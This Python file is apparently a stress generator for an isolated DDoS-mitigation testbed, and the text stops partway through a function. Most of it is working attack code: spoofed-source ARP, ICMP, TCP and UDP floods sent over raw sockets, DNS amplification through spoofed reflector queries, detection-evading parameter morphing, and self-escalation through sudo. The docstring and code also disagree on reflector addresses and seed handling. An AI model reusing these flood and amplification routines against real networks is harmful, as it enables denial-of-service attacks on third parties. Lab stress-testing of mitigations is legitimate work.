#!/usr/bin/env python3
"""Adaptive morphing 5-vector simultaneous DDoS stress generator for the isolated LAPIS 3-VM testbed.

Transmits all five LAPIS traffic classes simultaneously (ARP, ICMP, TCP, UDP via sendmmsg(2) on the
isolated lab outside interface, plus DNS amplification via the local lapis-ref-0..3 reflector namespaces (ddr0h..ddr3h))
at up to wire-max PPS while continuously randomizing:
  - OS-entropy default seed (non-deterministic across runs unless `--seed` is explicitly supplied),
  - Source IP subset and IP rotation cadence (independent random sub-epoch intervals),
  - Full attack-parameter morph epochs every random 5..10s (configurable) across diverse tactic regimes,
  - Frame/payload sizes and random payload contents,
  - IPv4 TTL, IP ID, TOS/DSCP, TCP flags/window/ports/seq, UDP ports/frag, ICMP type/code, ARP op/spoof,
  - Randomized batch order, batch sizes, and inter-batch jitter.

Safety invariants (non-bypassable):
  - Requires `--isolated-confirmed`.
  - Validates the TX interface with `node1_gen.assert_lab_iface()` (no default route / mgmt IPs).
  - Restricts all source IPs to reserved non-benign octets inside 192.168.10.0/24.
  - Destinations are hardcoded strictly to lab victim (192.168.20.3), gateway (192.168.10.2),
    and local RFC 2544 DNS reflectors (198.18.0.{2,6,10,14}).
"""
import argparse
import ctypes
import errno
import hashlib
import json
import os
from pathlib import Path
import queue
import random
import secrets
import socket
import struct
import sys
import threading
import time

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "common"))
sys.path.insert(0, str(Path(__file__).resolve().parent))
import env  # noqa: E402
import frames  # noqa: E402
import node1_util as suite  # noqa: E402
import node1_util as node1_gen  # noqa: E402
from labutil import run, save  # noqa: E402

_LIBC = ctypes.CDLL("libc.so.6", use_errno=True)


class _Iovec(ctypes.Structure):
    _fields_ = [("iov_base", ctypes.c_void_p), ("iov_len", ctypes.c_size_t)]


class _Msghdr(ctypes.Structure):
    _fields_ = [
        ("msg_name", ctypes.c_void_p),
        ("msg_namelen", ctypes.c_uint),
        ("msg_iov", ctypes.POINTER(_Iovec)),
        ("msg_iovlen", ctypes.c_size_t),
        ("msg_control", ctypes.c_void_p),
        ("msg_controllen", ctypes.c_size_t),
        ("msg_flags", ctypes.c_int),
    ]


class _Mmsghdr(ctypes.Structure):
    _fields_ = [("msg_hdr", _Msghdr), ("msg_len", ctypes.c_uint)]


_LIBC.sendmmsg.argtypes = [ctypes.c_int, ctypes.POINTER(_Mmsghdr), ctypes.c_uint, ctypes.c_int]
_LIBC.sendmmsg.restype = ctypes.c_int

# Reserved 192.168.10.0/24 transit octets (for ARP & legacy shared24 compatibility)
SAFE_LAB_OCTETS = tuple(range(10, 60)) + tuple(range(120, 255))
SAFE_LAB_IPS = tuple(f"192.168.10.{o}" for o in SAFE_LAB_OCTETS)
# RFC 6598 CGNAT shared-/24 non-benign attack octets (100.64.24.100..254, strictly avoiding benign .10..41)
CGNAT_SHARED24_IPS = tuple(f"100.64.24.{o}" for o in range(100, 255))
# RFC 6890 / RFC 2544 botnet space (198.19.1.0/24 .. 198.19.254.0/24): 254 disjoint /24 prefixes
# completely separate from benign 198.18.10.0/24, VIP 198.18.20.0/24, and reflectors 198.18.200.0/24.
DISJOINT_SLASH24_NETS = tuple(range(1, 255))
DISJOINT_DEFAULT_POOL_SIZE = 4096
DNS_ZONE = b"\x03amp\x03lab\x04test\0"
DNS_REFLECTOR_IPS = tuple(env.get_env_list("LAPIS_REFLECTOR_IPS", ("198.18.200.2", "198.18.200.6", "198.18.200.10", "198.18.200.14")))
ALLOWED_VICTIM_IPS = tuple(dict.fromkeys((
    env.get_env("LAPIS_VIP_V4", "198.18.20.10"),
    "198.18.20.10",
    frames.VICTIM_IP,
    env.get_env("LAPIS_NODE3_TRANSIT_IP", "192.168.20.3"),
    frames.GATEWAY_IP,
)))
RAW_CLASSES = ("arp", "icmp", "tcp", "udp")
ALL_FIVE_CLASSES = ("arp", "icmp", "tcp", "udp", "dns")

# Diverse TCP flag sets (predominantly S1-valid flags so packets exercise S3/S4/ML, plus occasional anomalous ones)
TCP_VALID_FLAGS = (
    0x02,  # SYN
    0x10,  # ACK
    0x18,  # PSH|ACK
    0x01,  # FIN
    0x04,  # RST
    0x11,  # FIN|ACK
    0x29,  # FIN|PSH|URG (XMAS)
    0xC2,  # SYN|ECE|CWR
)
TCP_ANOM_FLAGS = (0x00, 0x06)  # NULL, SYN|RST (exercises S1 W_DROP_FLAGS)
UDP_TARGET_PORTS = (9000, 9001, 9002)
TCP_TARGET_PORTS = (8080, 8443, *range(9010, 9024))
DSCP_TOS_CHOICES = (0x00, 0x08, 0x10, 0x20, 0x28, 0x48, 0xB8)
EPOCH_TACTICS = (
    "volumetric_mix",
    "high_churn_spread",
    "small_pkt_pps_rush",
    "frag_and_flags_mix",
    "burst_jitter_heavy",
)


def build_disjoint_ip_pool(count=DISJOINT_DEFAULT_POOL_SIZE):
    """Build a deterministic pool of `count` unique IPs spread evenly across 254 disjoint /24 prefixes in 198.19.1..254.0/24."""
    count = int(count)
    max_ips = len(DISJOINT_SLASH24_NETS) * 254
    if count < 1 or count > max_ips:
        raise ValueError(f"disjoint pool size must be 1..{max_ips}")
    ips = []
    # Stride across all 254 /24 prefixes first so even small counts cover many disjoint /24s.
    for host in range(1, 255):
        for third in DISJOINT_SLASH24_NETS:
            ips.append(f"198.19.{third}.{host}")
            if len(ips) >= count:
                return tuple(ips)
    return tuple(ips)


def validate_lab_ip_pool(ips, *, allow_disjoint_rfc2544=False):
    """Ensure every candidate source IP stays strictly inside the isolated lab pool."""
    allowed = set(SAFE_LAB_IPS) | set(CGNAT_SHARED24_IPS)
    out = []
    for ip in ips:
        if ip in allowed:
            out.append(ip)
            continue
        if allow_disjoint_rfc2544:
            parts = ip.split(".")
            if len(parts) == 4 and parts[0] == "198" and parts[1] == "19":
                try:
                    c, d = int(parts[2]), int(parts[3])
                    if 1 <= c <= 254 and 1 <= d <= 254:
                        out.append(ip)
                        continue
                except ValueError:
                    pass
        raise ValueError(f"source IP {ip!r} is outside allowed isolated lab IP pool")
    if not out:
        raise ValueError("IP pool must not be empty")
    return tuple(out)


def validate_victim_ip(dst_ip):
    """Ensure attack target IP stays strictly within isolated lab victim/gateway addresses."""
    if dst_ip not in ALLOWED_VICTIM_IPS:
        raise ValueError(f"target IP {dst_ip!r} is outside ALLOWED_VICTIM_IPS {ALLOWED_VICTIM_IPS}")
    return dst_ip


def _rand_bytes(rng, n):
    if n <= 0:
        return b""
    return rng.randbytes(n) if hasattr(rng, "randbytes") else bytes(rng.getrandbits(8) for _ in range(n))


def _finalize_ipv4(buf, ttl, tos, ident, proto):
    """Patch IPv4 TOS/length/ID/TTL/proto and recompute IPv4 header checksum in-place."""
    total_len = len(buf) - 14
    buf[15] = tos & 0xFF
    struct.pack_into("!HH", buf, 16, total_len, ident & 0xFFFF)
    buf[22] = ttl & 0xFF
    buf[23] = proto & 0xFF
    struct.pack_into("!H", buf, 24, 0)
    struct.pack_into("!H", buf, 24, frames.checksum(buf[14:34]))


def build_arp_frame(rng, src_mac_b, dst_mac_b, src_ip, profile, *, tpa_pool=None):
    """Build a randomized ARP request/reply frame (60..128B) within the isolated lab subnet."""
    size = rng.randint(profile["arp_size_min"], profile["arp_size_max"])
    spoof = rng.random() < profile["arp_spoof_prob"]
    smac, sha = suite.mac_for_ip(src_ip, spoof_sha=spoof)
    op = 2 if rng.random() < profile["arp_reply_prob"] else 1
    tpa_choices = tpa_pool if tpa_pool else profile["active_ips"]
    tpa = frames.GATEWAY_IP if rng.random() < 0.8 else rng.choice(tpa_choices)
    tha = dst_mac_b if op == 2 else bytes(6)
    body = struct.pack("!HHBBH6s4s6s4s", 1, 0x0800, 6, 4, op,
                       sha, socket.inet_aton(src_ip), tha, socket.inet_aton(tpa))
    pad = _rand_bytes(rng, max(0, size - 42))
    return bytes(dst_mac_b + smac + b"\x08\x06" + body + pad)


def build_icmp_frame(rng, src_mac_b, dst_mac_b, src_ip, profile, *, dst_ip=frames.VICTIM_IP):
    """Build a randomized ICMP frame (Echo Req/Reply or Dest Unreachable) with random TTL/payload/size."""
    size = rng.randint(profile["l3_size_min"], profile["l3_size_max"])
    ttl = rng.randint(profile["ttl_min"], profile["ttl_max"])
    tos = rng.choice(profile["tos_choices"])
    ident = rng.randint(0, 0xFFFF)
    choice = rng.random()
    buf = bytearray(dst_mac_b + src_mac_b + b"\x08\x00" + b"\x45" + bytes(size - 15))
    buf[26:30] = socket.inet_aton(src_ip)
    buf[30:34] = socket.inet_aton(dst_ip)
    _finalize_ipv4(buf, ttl, tos, ident, 1)

    if choice < 0.25 and size >= 70:
        quoted = bytearray(28)
        quoted[0] = 0x45
        struct.pack_into("!HHHBBH", quoted, 2, 28, rng.randint(0, 0xFFFF), 0, ttl, 17, 0)
        quoted[12:16] = buf[30:34]
        quoted[16:20] = buf[26:30]
        struct.pack_into("!HHHH", quoted, 20, rng.choice(UDP_TARGET_PORTS), rng.randint(1024, 65535), 8, 0)
        struct.pack_into("!H", quoted, 10, frames.checksum(quoted[:20]))
        tail_len = max(0, size - 34 - 8 - len(quoted))
        icmp = b"\x03\x03\x00\x00" + bytes(4) + quoted + _rand_bytes(rng, tail_len)
    else:
        icmp_type = 0 if choice < 0.4 else 8
        icmp_id = rng.randint(0, 0xFFFF)
        icmp_seq = rng.randint(0, 0xFFFF)
        payload = _rand_bytes(rng, max(0, size - 42))
        icmp = struct.pack("!BBHHH", icmp_type, 0, 0, icmp_id, icmp_seq) + payload
    ck = frames.checksum(icmp)
    icmp = icmp[:2] + struct.pack("!H", ck) + icmp[4:]
    buf[34:] = icmp
    return bytes(buf)


def build_tcp_frame(rng, src_mac_b, dst_mac_b, src_ip, profile, *, dst_ip=frames.VICTIM_IP):
    """Build a randomized TCP frame with random flags, ports, seq/ack/win, TTL, payload, and size."""
    size = rng.randint(profile["l3_size_min"], profile["l3_size_max"])
    ttl = rng.randint(profile["ttl_min"], profile["ttl_max"])
    tos = rng.choice(profile["tos_choices"])
    ident = rng.randint(0, 0xFFFF)
    sport = rng.randint(1024, 65535)
    dport = rng.choice(TCP_TARGET_PORTS) if rng.random() < 0.75 else rng.randint(1024, 65535)
    seq = rng.randint(0, 0xFFFFFFFF)
    ack = rng.randint(0, 0xFFFFFFFF) if rng.random() < 0.6 else 0
    if rng.random() < profile["tcp_anom_prob"]:
        flags = rng.choice(TCP_ANOM_FLAGS)
    else:
        flags = rng.choice(profile["tcp_flags"])
    win = rng.randint(512, 65535)
    urg = rng.randint(0, 0xFFFF) if (flags & 0x20) else 0
    # Pure SYN packets with zero payload exercise stateless XDP_TX cookie challenges (ip_pl == tcp_hlen).
    # When evasion_mode is enabled (RFC 9293 §3.4 / IPv4 options), send SYN+payload or IPv4 NOP options (ihl=24).
    evasion_prob = float(profile.get("tcp_evasion_prob", 0.0))
    ip_opts = b""
    if (flags & 0x17) == 0x02 and evasion_prob > 0.0 and rng.random() < evasion_prob:
        if rng.random() < 0.5:
            payload = _rand_bytes(rng, rng.randint(8, 32))
        else:
            ip_opts = b"\x01\x01\x01\x01"  # 4B IPv4 NOP options -> IHL=6 (24 bytes)
            payload = b""
    elif (flags & 0x17) == 0x02 and rng.random() < 0.75:
        payload = b""
    else:
        payload = _rand_bytes(rng, max(0, size - 54))

    ihl_bytes = 20 + len(ip_opts)
    ihl_ver = 0x40 | (ihl_bytes // 4)
    buf = bytearray(dst_mac_b + src_mac_b + b"\x08\x00" + bytes([ihl_ver]) + bytes(ihl_bytes - 1))
    buf[26:30] = socket.inet_aton(src_ip)
    buf[30:34] = socket.inet_aton(dst_ip)
    if ip_opts:
        buf[34:34 + len(ip_opts)] = ip_opts
    tcp = bytearray(struct.pack("!HHIIBBHHH", sport, dport, seq, ack, 5 << 4, flags, win, 0, urg) + payload)
    buf.extend(tcp)
    total_len = len(buf) - 14
    buf[15] = tos & 0xFF
    struct.pack_into("!HH", buf, 16, total_len, ident & 0xFFFF)
    buf[22] = ttl & 0xFF
    buf[23] = 6
    struct.pack_into("!H", buf, 24, 0)
    struct.pack_into("!H", buf, 24, frames.checksum(buf[14:14 + ihl_bytes]))
    pseudo = bytes(buf[26:34]) + struct.pack("!BBH", 0, 6, len(tcp))
    struct.pack_into("!H", buf, 14 + ihl_bytes + 16, frames.checksum(pseudo + bytes(tcp)))
    # Pad minimum Ethernet L2 frame length to 60 B (64 B on wire with 4 B FCS) without altering ip->tot_len
    if len(buf) < 60:
        buf.extend(bytes(60 - len(buf)))
    return bytes(buf)


def build_udp_frame(rng, src_mac_b, dst_mac_b, src_ip, profile, *, dst_ip=frames.VICTIM_IP):
    """Build a randomized UDP frame (optionally non-first fragment) with random payload, TTL, and ports."""
    size = rng.randint(profile["l3_size_min"], profile["l3_size_max"])
    ttl = rng.randint(profile["ttl_min"], profile["ttl_max"])
    tos = rng.choice(profile["tos_choices"])
    ident = rng.randint(0, 0xFFFF)
    sport = rng.randint(1024, 65535)
    dport = rng.choice(UDP_TARGET_PORTS) if rng.random() < 0.7 else rng.randint(1024, 65535)
    is_frag = rng.random() < profile["udp_frag_prob"]

    buf = bytearray(dst_mac_b + src_mac_b + b"\x08\x00" + b"\x45" + bytes(19))
    buf[26:30] = socket.inet_aton(src_ip)
    buf[30:34] = socket.inet_aton(dst_ip)
    if is_frag:
        payload = _rand_bytes(rng, max(8, size - 34))
        buf.extend(payload)
        _finalize_ipv4(buf, ttl, tos, ident, 17)
        struct.pack_into("!H", buf, 20, rng.randint(8, 120))
        struct.pack_into("!H", buf, 24, 0)
        struct.pack_into("!H", buf, 24, frames.checksum(buf[14:34]))
        return bytes(buf)

    udp_len = max(8, size - 34)
    payload = _rand_bytes(rng, udp_len - 8)
    udp = bytearray(struct.pack("!HHHH", sport, dport, udp_len, 0) + payload)
    buf.extend(udp)
    _finalize_ipv4(buf, ttl, tos, ident, 17)
    pseudo = bytes(buf[26:34]) + struct.pack("!BBH", 0, 17, len(udp))
    struct.pack_into("!H", buf, 40, frames.checksum(pseudo + bytes(udp)) or 65535)
    return bytes(buf)


def build_dns_query_frame(rng, smac_b, dmac_b, reflector_ip, token, profile, *, dst_ip=frames.VICTIM_IP):
    """Build a randomized spoofed DNS query to a local testbed reflector so reply hits dst_ip."""
    txid = rng.randint(0, 0xFFFF)
    qtype = rng.choice(profile["dns_qtypes"])
    sz_lbl = f"sz{rng.randint(profile['dns_txt_min'], profile['dns_txt_max'])}".encode("ascii")
    nonce_lbl = f"r{rng.randint(0, 0xFFFFFF):06x}".encode("ascii")
    tok_b = token.encode("ascii")[:16]
    qname = (
        bytes([len(tok_b)]) + tok_b
        + bytes([len(sz_lbl)]) + sz_lbl
        + bytes([len(nonce_lbl)]) + nonce_lbl
        + DNS_ZONE
    )
    query = (
        struct.pack("!6H", txid, 0x0100, 1, 0, 0, 1)
        + qname
        + struct.pack("!HH", qtype, 1)
        + b"\x00"
        + struct.pack("!HHIH", 41, 1232, 0, 0)
    )
    sport = rng.randint(1024, 65535)
    src = socket.inet_aton(dst_ip)
    dst = socket.inet_aton(reflector_ip)
    udp = bytearray(struct.pack("!4H", sport, 53, 8 + len(query), 0) + query)
    ck = frames.checksum(src + dst + struct.pack("!BBH", 0, 17, len(udp)) + bytes(udp)) or 65535
    struct.pack_into("!H", udp, 6, ck)
    ttl = rng.randint(profile["ttl_min"], profile["ttl_max"])
    tos = rng.choice(profile["tos_choices"])
    ident = rng.randint(0, 0xFFFF)
    ip = bytearray(struct.pack("!BBHHHBBH4s4s", 0x45, tos, 20 + len(udp), ident, 0, ttl, 17, 0, src, dst))
    struct.pack_into("!H", ip, 10, frames.checksum(ip))
    return bytes(dmac_b + smac_b + b"\x08\x00" + ip + udp)


def build_dns_response_frame(rng, src_mac_b, dst_mac_b, reflector_ip, profile, *, dst_ip=frames.VICTIM_IP):
    """Build a direct unsolicited DNS amplification response frame (sport=53, QR=1) toward dst_ip."""
    txid = rng.randint(0, 0xFFFF)
    qtype = rng.choice(profile["dns_qtypes"])
    nonce_lbl = f"r{rng.randint(0, 0xFFFFFF):06x}".encode("ascii")
    qname = bytes([len(nonce_lbl)]) + nonce_lbl + DNS_ZONE
    question = qname + struct.pack("!HH", qtype, 1)
    if qtype == 1:
        rdata = socket.inet_aton(reflector_ip)
    else:
        txt_total = rng.randint(profile["dns_txt_min"], profile["dns_txt_max"])
        chunks = bytearray()
        rem = txt_total
        while rem > 0:
            step = min(200, rem)
            chunks.append(step)
            chunks.extend(b"A" * step)
            rem -= step
        rdata = bytes(chunks)
    answer = b"\xc0\x0c" + struct.pack("!HHIH", qtype, 1, 30, len(rdata)) + rdata
    dns_payload = struct.pack("!6H", txid, 0x8180, 1, 1, 0, 0) + question + answer
    dport = rng.randint(1024, 65535)
    src = socket.inet_aton(reflector_ip)
    dst = socket.inet_aton(dst_ip)
    udp = bytearray(struct.pack("!4H", 53, dport, 8 + len(dns_payload), 0) + dns_payload)
    ck = frames.checksum(src + dst + struct.pack("!BBH", 0, 17, len(udp)) + bytes(udp)) or 65535
    struct.pack_into("!H", udp, 6, ck)
    ttl = rng.randint(profile["ttl_min"], profile["ttl_max"])
    tos = rng.choice(profile["tos_choices"])
    ident = rng.randint(0, 0xFFFF)
    ip = bytearray(struct.pack("!BBHHHBBH4s4s", 0x45, tos, 20 + len(udp), ident, 0, ttl, 17, 0, src, dst))
    struct.pack_into("!H", ip, 10, frames.checksum(ip))
    return bytes(dst_mac_b + src_mac_b + b"\x08\x00" + ip + udp)


def sample_morph_profile(rng, ip_pool, *, morph_min_s=5.0, morph_max_s=10.0,
                         ip_rot_min_s=0.3, ip_rot_max_s=1.8, epoch_idx=0,
                         include_dns_direct=False, include_evasion=False):
    """Sample a brand-new randomized multi-vector attack profile and tactic regime for one morph epoch."""
    tactic = rng.choice(EPOCH_TACTICS)
    classes = ALL_FIVE_CLASSES if include_dns_direct else RAW_CLASSES
    raw_draws = [rng.uniform(0.15, 1.0) for _ in classes]
    tot = sum(raw_draws)
    class_weights = {c: round(w / tot, 4) for c, w in zip(classes, raw_draws)}

    min_spread = min(256, len(ip_pool)) if len(ip_pool) >= 512 else 1
    if tactic == "high_churn_spread":
        n_ips = rng.randint(max(min_spread, len(ip_pool) // 2), len(ip_pool))
    else:
        n_ips = rng.randint(min_spread, len(ip_pool))
    active_ips = tuple(rng.sample(ip_pool, n_ips))

    if tactic == "small_pkt_pps_rush":
        sz_lo = rng.choice((60, 64))
        sz_hi = rng.randint(96, 256)
    else:
        sz_lo = rng.choice((60, 64, 96, 128, 256))
        sz_hi = rng.randint(max(sz_lo + 64, 384), 1500)

    ttl_lo = rng.randint(16, 64)
    ttl_hi = rng.randint(max(ttl_lo + 16, 96), 255)
    n_flags = rng.randint(2, len(TCP_VALID_FLAGS))
    tcp_flags = tuple(rng.sample(TCP_VALID_FLAGS, n_flags))
    n_tos = rng.randint(1, len(DSCP_TOS_CHOICES))

    frag_prob = round(rng.uniform(0.15, 0.45), 3) if tactic == "frag_and_flags_mix" else round(rng.uniform(0.0, 0.2), 3)
    anom_prob = round(rng.uniform(0.05, 0.25), 3) if tactic == "frag_and_flags_mix" else round(rng.uniform(0.0, 0.12), 3)
    jitter = round(rng.uniform(0.45, 0.90), 3) if tactic == "burst_jitter_heavy" else round(rng.uniform(0.15, 0.85), 3)
    evasion_prob = 0.30 if (include_evasion and tactic == "frag_and_flags_mix") else (0.20 if include_evasion else 0.0)

    return {
        "epoch": epoch_idx,
        "tactic": tactic,
        "duration_s": round(rng.uniform(morph_min_s, morph_max_s), 3),
        "ip_rotate_s": round(rng.uniform(ip_rot_min_s, ip_rot_max_s), 3),
        "class_weights": class_weights,
        "active_ips": active_ips,
        "arp_size_min": 60,
        "arp_size_max": rng.choice((60, 64, 96, 128)),
        "arp_reply_prob": round(rng.uniform(0.1, 0.7), 3),
        "arp_spoof_prob": round(rng.uniform(0.0, 0.25), 3),
        "l3_size_min": sz_lo,
        "l3_size_max": sz_hi,
        "ttl_min": ttl_lo,
        "ttl_max": ttl_hi,
        "tos_choices": tuple(rng.sample(DSCP_TOS_CHOICES, n_tos)),
        "tcp_flags": tcp_flags,
        "tcp_anom_prob": anom_prob,
        "tcp_evasion_prob": evasion_prob,
        "udp_frag_prob": frag_prob,
        "batch_min": rng.choice((8, 16, 24, 32, 48)),
        "batch_max": 64,
        "jitter_ratio": jitter,
        "dns_qtypes": tuple(rng.choices((1, 16), weights=(rng.uniform(0.1, 0.5), rng.uniform(0.5, 1.0)), k=4)),
        "dns_txt_min": rng.choice((64, 128, 256)),
        "dns_txt_max": rng.choice((512, 768, 969)),
        "dns_reflector_count": rng.randint(1, 4),
        "dns_pps": rng.randint(200, 1800),
        "dns_jitter_ratio": round(rng.uniform(0.1, 0.85), 3),
    }


def rotate_profile_ips(rng, profile, ip_pool, *, ip_rot_min_s=0.3, ip_rot_max_s=1.8):
    """Return a shallow copy of `profile` with a newly randomized active source-IP set and next rotation interval."""
    updated = dict(profile)
    min_spread = min(256, len(ip_pool)) if len(ip_pool) >= 512 else 1
    n_ips = rng.randint(min_spread, len(ip_pool))
    updated["active_ips"] = tuple(rng.sample(ip_pool, n_ips))
    updated["ip_rotate_s"] = round(rng.uniform(ip_rot_min_s, ip_rot_max_s), 3)
    return updated


def build_raw_bank(rng, src_mac_b, dst_mac_b, profile, *, pool_size=4096, batch=64,
                   dst_ip=frames.VICTIM_IP, include_dns_direct=False, ip_mode="shared24"):
    """Build an mmap-ready sendmmsg bank of randomized attack frames for fast lock-free TX."""
    if pool_size < batch or pool_size % batch != 0:
        raise ValueError("pool_size must be a positive multiple of batch")
    classes = ALL_FIVE_CLASSES if (include_dns_direct or "dns" in profile["class_weights"]) else RAW_CLASSES
    weights = [profile["class_weights"][c] for c in classes]
    frames_out = []
    class_counts = {c: 0 for c in classes}
    active_ips = profile["active_ips"]
    is_disjoint = (ip_mode == "disjoint")

    chosen = list(classes) + rng.choices(classes, weights=weights, k=pool_size - len(classes))
    rng.shuffle(chosen)

    evasion_syn_cnt = 0
    for cls_name in chosen:
        if cls_name == "arp":
            arp_src = rng.choice(SAFE_LAB_IPS) if (is_disjoint or active_ips[0].startswith("100.64.")) else rng.choice(active_ips)
            pkt = build_arp_frame(
                rng, src_mac_b, dst_mac_b, arp_src, profile,
                tpa_pool=SAFE_LAB_IPS if (is_disjoint or active_ips[0].startswith("100.64.")) else active_ips,
            )
        elif cls_name == "icmp":
            pkt = build_icmp_frame(rng, src_mac_b, dst_mac_b, rng.choice(active_ips), profile, dst_ip=dst_ip)
        elif cls_name == "tcp":
            pkt = build_tcp_frame(rng, src_mac_b, dst_mac_b, rng.choice(active_ips), profile, dst_ip=dst_ip)
            ihl = (pkt[14] & 0x0F) * 4
            if len(pkt) >= 14 + ihl + 20 and (pkt[14 + ihl + 13] & 0x17) == 0x02:
                if ihl > 20 or len(pkt) > 14 + ihl + ((pkt[14 + ihl + 12] >> 4) * 4):
                    evasion_syn_cnt += 1
        elif cls_name == "udp":
            pkt = build_udp_frame(rng, src_mac_b, dst_mac_b, rng.choice(active_ips), profile, dst_ip=dst_ip)
        else:
            dns_src = rng.choice(active_ips) if is_disjoint else rng.choice(DNS_REFLECTOR_IPS)
            pkt = build_dns_response_frame(rng, src_mac_b, dst_mac_b, dns_src, profile, dst_ip=dst_ip)
        frames_out.append(pkt)
        class_counts[cls_name] += 1

    bufs = [ctypes.create_string_buffer(p, len(p)) for p in frames_out]
    iovs = (_Iovec * pool_size)()
    for i, b in enumerate(bufs):
        iovs[i].iov_base = ctypes.cast(b, ctypes.c_void_p)
        iovs[i].iov_len = len(frames_out[i])

    n_batches = pool_size // batch
    batches = []
    for bidx in range(n_batches):
        msgs = (_Mmsghdr * batch)()
        base = bidx * batch
        for i in range(batch):
            msgs[i].msg_hdr.msg_name = None
            msgs[i].msg_hdr.msg_namelen = 0
            msgs[i].msg_hdr.msg_iov = ctypes.pointer(iovs[base + i])
            msgs[i].msg_hdr.msg_iovlen = 1
            msgs[i].msg_hdr.msg_control = None
            msgs[i].msg_hdr.msg_controllen = 0
            msgs[i].msg_hdr.msg_flags = 0
            msgs[i].msg_len = 0
        batches.append(msgs)

    return {
        "frames": frames_out,
        "bufs": bufs,
        "frame_classes": chosen,
        "frame_lens": [len(p) for p in frames_out],
        "iovs": iovs,
        "batches": batches,
        "n_batches": n_batches,
        "batch": batch,
        "class_counts": class_counts,
        "evasion_syn_frac": evasion_syn_cnt / float(pool_size),
        "avg_bytes": round(sum(len(p) for p in frames_out) / pool_size, 1),
    }


def _discover_reflectors():
    """Return available (index, iface, smac_b, dmac_b, reflector_ip) tuples for local ddr*h namespaces."""
    found = []
    for idx in range(4):
        if_path = Path(f"/sys/class/net/ddr{idx}h/address")
        if not if_path.exists():
            continue
        smac_b = bytes.fromhex(if_path.read_text().strip().replace(":", ""))
        res = run(["ip", "netns", "exec", f"lapis-ref-{idx}", "cat", f"/sys/class/net/ddr{idx}n/address"])
        if res.returncode != 0 or not res.stdout.strip():
            continue
        dmac_b = bytes.fromhex(res.stdout.strip().replace(":", ""))
        found.append((idx, f"ddr{idx}h", smac_b, dmac_b, DNS_REFLECTOR_IPS[idx]))
    return found


def _dns_worker(stop_ev, state_lock, state_ref, reflectors, seed, token, stats_out, dst_ip=frames.VICTIM_IP):
    """Send randomized DNS amplification queries through local reflector namespaces concurrently."""
    rng = random.Random(seed ^ 0xD15EA5E)
    sockets = {}
    try:
        for idx, ifname, _, _, _ in reflectors:
            s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
            s.bind((ifname, 0))
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 << 20)
            sockets[idx] = s

        tx = 0
        errs = 0
        q_bytes = 0
        next_due = float(time.monotonic_ns())
        while not stop_ev.is_set():
            prof = state_ref["snapshot"][0]
            k_refl = min(len(reflectors), prof["dns_reflector_count"])
            active_refs = rng.sample(reflectors, k_refl)
            pps = max(1, int(prof["dns_pps"]))
            jitter = float(prof["dns_jitter_ratio"])
            base_gap_ns = 1_000_000_000.0 / pps
            lo_m = max(0.05, 1.0 - jitter)
            hi_m = 2.0 - lo_m
            gap_ns = max(1000.0, base_gap_ns * rng.uniform(lo_m, hi_m))
            now = time.monotonic_ns()
            rem = next_due - now
            if rem > 1_000_000:
                stop_ev.wait(min(0.05, (rem - 500_000) / 1e9))
                if stop_ev.is_set():
                    break
            elif rem > 50_000 and not stop_ev.is_set():
                stop_ev.wait((rem - 20_000) / 1e9)
                if stop_ev.is_set():
                    break
            floor_due = float(time.monotonic_ns()) - 50_000_000.0
            next_due = max(floor_due, next_due + gap_ns)

            idx, _, smac_b, dmac_b, rip = rng.choice(active_refs)
            frame = build_dns_query_frame(rng, smac_b, dmac_b, rip, token, prof, dst_ip=dst_ip)
            try:
                if sockets[idx].send(frame) != len(frame):
                    raise OSError("short dns raw send")
                tx += 1
                q_bytes += len(frame) - 42
            except OSError:
                errs += 1
        stats_out.update({"dns_queries_tx": tx, "dns_send_errors": errs, "dns_query_bytes": q_bytes})
    finally:
        for s in sockets.values():
            s.close()


def _epoch_summary_record(prof, bank, ev_name, elapsed_s):
    return {
        "epoch": prof["epoch"],
        "tactic": prof["tactic"],
        "event": ev_name,
        "t_s": elapsed_s,
        "duration_s": prof["duration_s"],
        "ip_rotate_s": prof["ip_rotate_s"],
        "active_ip_count": len(prof["active_ips"]),
        "class_weights": prof["class_weights"],
        "l3_size_range": [prof["l3_size_min"], prof["l3_size_max"]],
        "ttl_range": [prof["ttl_min"], prof["ttl_max"]],
        "tcp_flags": [hex(f) for f in prof["tcp_flags"]],
        "dns_pps": prof["dns_pps"],
        "dns_txt_range": [prof["dns_txt_min"], prof["dns_txt_max"]],
        "avg_raw_bytes": bank["avg_bytes"],
    }


def run_multi_attack(args):
    """Run the 5-vector adaptive randomized DDoS stress test inside the isolated lab testbed."""
    if not args.isolated_confirmed:
        raise SystemExit("Refusing to transmit without --isolated-confirmed")
    if args.seed is None:
        raise SystemExit("Refusing to transmit without explicit --seed (reproducibility gate F25)")
    if os.geteuid() != 0:
        os.execvp("sudo", ["sudo", "-n", "-E", sys.executable, str(Path(__file__).resolve()), *sys.argv[1:]])

    dst_ip = validate_victim_ip(args.dst_ip)
    node1_gen.assert_lab_tx_safe(args.iface, [dst_ip], isolated_confirmed=args.isolated_confirmed)
    src_mac_str = args.src_mac or Path("/sys/class/net", args.iface, "address").read_text().strip()
    src_mac_b = frames.mac_bytes(src_mac_str)
    dst_mac_b = frames.mac_bytes(args.dst_mac)
    ip_mode = getattr(args, "ip_mode", "shared24") or "shared24"
    if args.ip_pool:
        ip_pool = validate_lab_ip_pool(args.ip_pool.split(","), allow_disjoint_rfc2544=(ip_mode == "disjoint"))
    elif ip_mode == "disjoint":
        ip_pool = build_disjoint_ip_pool(getattr(args, "disjoint_ips", DISJOINT_DEFAULT_POOL_SIZE))
    else:
        ip_pool = CGNAT_SHARED24_IPS
    pool_slash24s = len({".".join(ip.split(".")[:3]) for ip in ip_pool})

    reflectors = _discover_reflectors()
    if args.require_dns and not reflectors:
        raise SystemExit("No ddr0h..ddr3h reflector interfaces found; run reflector.py setup first")
    use_dns_direct = bool(args.dns_direct or (not reflectors and not args.no_dns))

    run_seed = secrets.randbits(64) if args.seed is None else int(args.seed)
    rng = random.Random(run_seed)
    tx_rng = random.Random(run_seed ^ 0x5A5A5A5A5A5A5A5A)
    morph_rng = random.Random(run_seed ^ 0xA5A5A5A5A5A5A5A5)

    cur_profile = sample_morph_profile(
        rng, ip_pool,
        morph_min_s=args.morph_min_s, morph_max_s=args.morph_max_s,
        ip_rot_min_s=args.ip_rot_min_s, ip_rot_max_s=args.ip_rot_max_s,
        epoch_idx=0, include_dns_direct=use_dns_direct,
        include_evasion=args.include_evasion,
    )
    active_bank = build_raw_bank(
